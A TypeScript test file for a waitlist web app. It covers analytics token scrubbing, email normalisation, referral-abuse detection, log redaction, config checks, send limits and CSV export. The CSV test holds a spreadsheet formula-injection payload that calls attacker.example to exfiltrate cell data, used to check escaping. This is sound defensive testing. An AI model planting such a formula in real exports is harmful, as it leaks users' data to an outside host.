import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { afterEach, test } from 'node:test'
import { scrubAnalyticsEvent } from './analytics'
import { csv } from './csv'
import { emailDriver } from './email'
import { emailKey } from './email-key'
import { describeError } from './log'
import { SEND_LIMITS, isLimited } from './rate-limit'
import { isFarmedReferral, isSelfReferral, registeredDomain } from './referral'
import { secret } from './crypto'

const ENV_KEYS = ['NODE_ENV', 'EMAIL_DRIVER', 'VERCEL', 'SITE_ALLOW_UNREADY_BRAND', 'WAITLIST_SECRET'] as const
const saved = Object.fromEntries(ENV_KEYS.map((k) => [k, process.env[k]]))
const env = process.env as Record<string, string | undefined>
const setEnv = (e: Partial<Record<(typeof ENV_KEYS)[number], string | undefined>>) => {
  for (const k of ENV_KEYS) delete env[k]
  for (const [k, v] of Object.entries(e)) if (v !== undefined) env[k] = v
}
afterEach(() => { for (const k of ENV_KEYS) { if (saved[k] === undefined) delete env[k]; else env[k] = saved[k] } })

test('analytics: /w/<token> is reported as /w/[token], nothing else changes', () => {
  const secretUrl = 'https://relife.example/w/abc123_secret-token?left=1#x'
  assert.deepEqual(scrubAnalyticsEvent({ type: 'pageview', url: secretUrl }), { type: 'pageview', url: 'https://relife.example/w/[token]' })
  assert.equal(scrubAnalyticsEvent({ type: 'pageview', url: 'https://relife.example/w/abc' }).url.includes('abc'), false)
  const home = { type: 'pageview', url: 'https://relife.example/?ref=ABCD2345' } as const
  assert.deepEqual(scrubAnalyticsEvent(home), home)
  assert.equal(scrubAnalyticsEvent({ type: 'event', url: '/w/secret' }).url, '/w/[token]')
})

test('email key: +tags, gmail dots and googlemail collapse; other domains keep their dots', () => {
  assert.equal(emailKey('Alice+test@Example.com'), 'alice@example.com')
  assert.equal(emailKey('a.l.i.c.e+x@gmail.com'), 'alice@gmail.com')
  assert.equal(emailKey('alice@googlemail.com'), 'alice@gmail.com')
  assert.equal(emailKey('a.lice@example.com'), 'a.lice@example.com')
  assert.notEqual(emailKey('alice@example.com'), emailKey('bob@example.com'))
})

test('self-referral: same mailbox alias or same IP is refused, however old the referrer is', () => {
  const base = { referrerEmail: 'alice@gmail.com', referrerIpHash: 'ip-a', email: 'bob@example.com', ipHash: 'ip-b' }
  assert.equal(isSelfReferral(base), false)
  assert.equal(isSelfReferral({ ...base, email: 'al.ice+farm1@googlemail.com' }), true)
  assert.equal(isSelfReferral({ ...base, ipHash: 'ip-a' }), true)
  assert.equal(isSelfReferral({ ...base, referrerIpHash: null }), false)
})

test('errors are logged without emails, params or tokens', () => {
  const token = 'x'.repeat(43)
  const drizzle = new Error(`Failed query: insert into "waitlist_signups" values ($1)\nparams: victim@example.com,${'a'.repeat(64)}`)
  ;(drizzle as { cause?: unknown }).cause = Object.assign(new Error('duplicate key'), { code: '23505', constraint_name: 'waitlist_signups_email_unique', detail: 'Key (email)=(victim@example.com) already exists.' })
  const text = describeError(drizzle)
  assert.match(text, /23505 waitlist_signups_email_unique/)
  assert.doesNotMatch(text, /victim|aaaaaaaa/)
  const loose = describeError(new Error(`resend said victim@example.com is bad, link /w/${token}`))
  assert.doesNotMatch(loose, /victim|xxxxxxxx/)
  assert.match(loose, /\[email\]/)
})

test('email driver: no default in production, console only in dev or a local preview, never on Vercel', () => {
  setEnv({ NODE_ENV: 'development' })
  assert.doesNotThrow(() => emailDriver()) // console by default in dev
  setEnv({ NODE_ENV: 'production' })
  assert.throws(() => emailDriver(), /EMAIL_DRIVER is not set/)
  setEnv({ NODE_ENV: 'production', EMAIL_DRIVER: 'console' })
  assert.throws(() => emailDriver(), /live confirmation links/)
  setEnv({ NODE_ENV: 'production', EMAIL_DRIVER: 'console', SITE_ALLOW_UNREADY_BRAND: '1', VERCEL: '1' })
  assert.throws(() => emailDriver(), /live confirmation links/)
  setEnv({ NODE_ENV: 'production', EMAIL_DRIVER: 'console', SITE_ALLOW_UNREADY_BRAND: '1' })
  assert.doesNotThrow(() => emailDriver()) // local preview build
  setEnv({ NODE_ENV: 'production', EMAIL_DRIVER: 'resend' })
  assert.doesNotThrow(() => emailDriver())
})

test('WAITLIST_SECRET is required in production even for a local preview build', () => {
  setEnv({ NODE_ENV: 'production', SITE_ALLOW_UNREADY_BRAND: '1' })
  assert.throws(() => secret(), /WAITLIST_SECRET is not set/)
  setEnv({ NODE_ENV: 'production', WAITLIST_SECRET: 'k' })
  assert.equal(secret(), 'k')
  setEnv({ NODE_ENV: 'development' })
  assert.equal(typeof secret(), 'string')
})

test('waitlist export (INFRA-2): cells that start like a formula get a leading quote', () => {
  const evil = '=HYPERLINK("https://attacker.example/?d="&A2,"Open")'
  assert.equal(csv(evil), `"'=HYPERLINK(""https://attacker.example/?d=""&A2,""Open"")"`)
  for (const v of ['=1+1', '+1', '-2+3@example.com', '@SUM(A1)', '\tcmd', '\rcmd']) assert.match(csv(v), /^"?'/, JSON.stringify(v))
  assert.equal(csv('news.example'), 'news.example')
  assert.equal(csv(12), '12')
  assert.equal(csv(null), '')
  assert.equal(csv(['health', 'mind']), 'health mind')
  assert.equal(csv('a,b'), '"a,b"')
})

test('send cap (INFRA-3): all confirm mails together are limited per hour', () => {
  const now = 1_000_000_000_000
  const max = SEND_LIMITS[0].max
  const sends = (n: number, ago: number) => Array.from({ length: n }, () => now - ago)
  assert.equal(isLimited(sends(max - 1, 1000), SEND_LIMITS, now), false)
  assert.equal(isLimited(sends(max, 1000), SEND_LIMITS, now), true)
  assert.equal(isLimited(sends(max, 61 * 60_000), SEND_LIMITS, now), false)
})

test('referral farming (INFRA-3): one friend per network, a few per private domain, any number from public providers', () => {
  const friend = (email: string, ipHash: string) => ({ email, ipHash })
  assert.equal(isFarmedReferral([], friend('a1@x.example', 'n1')), false)
  assert.equal(isFarmedReferral([friend('a1@x.example', 'n1')], friend('b@y.example', 'n1')), true)
  const catchAll = [friend('a1@x.example', 'n1'), friend('a2@x.example', 'n2')]
  assert.equal(isFarmedReferral(catchAll, friend('a3@X.example', 'n3')), true)
  assert.equal(isFarmedReferral(catchAll, friend('a3@y.example', 'n3')), false)
  // A catch-all domain answers for its subdomains too: they are one domain, not many.
  const subdomains = [friend('a1@x.example.com', 'n1'), friend('a2@y.example.com', 'n2')]
  assert.equal(isFarmedReferral(subdomains, friend('a3@z.example.com', 'n3')), true)
  assert.equal(isFarmedReferral([friend('a1@x.example.co.uk', 'n1'), friend('a2@y.example.co.uk', 'n2')], friend('a3@z.example.co.uk', 'n3')), true)
  assert.equal(isFarmedReferral([friend('a1@x.example.co.uk', 'n1'), friend('a2@y.example.co.uk', 'n2')], friend('a3@other.co.uk', 'n3')), false)
  const gmail = [friend('a1@gmail.com', 'n1'), friend('a2@gmail.com', 'n2')]
  assert.equal(isFarmedReferral(gmail, friend('a3@gmail.com', 'n3')), false)
})

test('confirm page (INFRA-4): a click posts the form, nothing confirms on load', () => {
  const page = readFileSync(new URL('../app/w/[token]/page.tsx', import.meta.url), 'utf8')
  assert.match(page, /<form method="post" action="\/api\/waitlist\/confirm">/)
  assert.doesNotMatch(page, /<noscript>\s*<form method="post" action="\/api\/waitlist\/confirm"/)
  const client = readFileSync(new URL('../components/status-client.tsx', import.meta.url), 'utf8')
  assert.doesNotMatch(client, /waitlist\/confirm/)
})

test('registeredDomain (INFRA-3): last two labels, three under a category such as co.uk', () => {
  assert.equal(registeredDomain('a@mail.Example.com'), 'example.com')
  assert.equal(registeredDomain('a@example.com'), 'example.com')
  assert.equal(registeredDomain('a@shop.example.co.uk'), 'example.co.uk')
  assert.equal(registeredDomain('a@sub.example.ac.in'), 'example.ac.in')
  assert.equal(registeredDomain('a@example.co'), 'example.co')
})
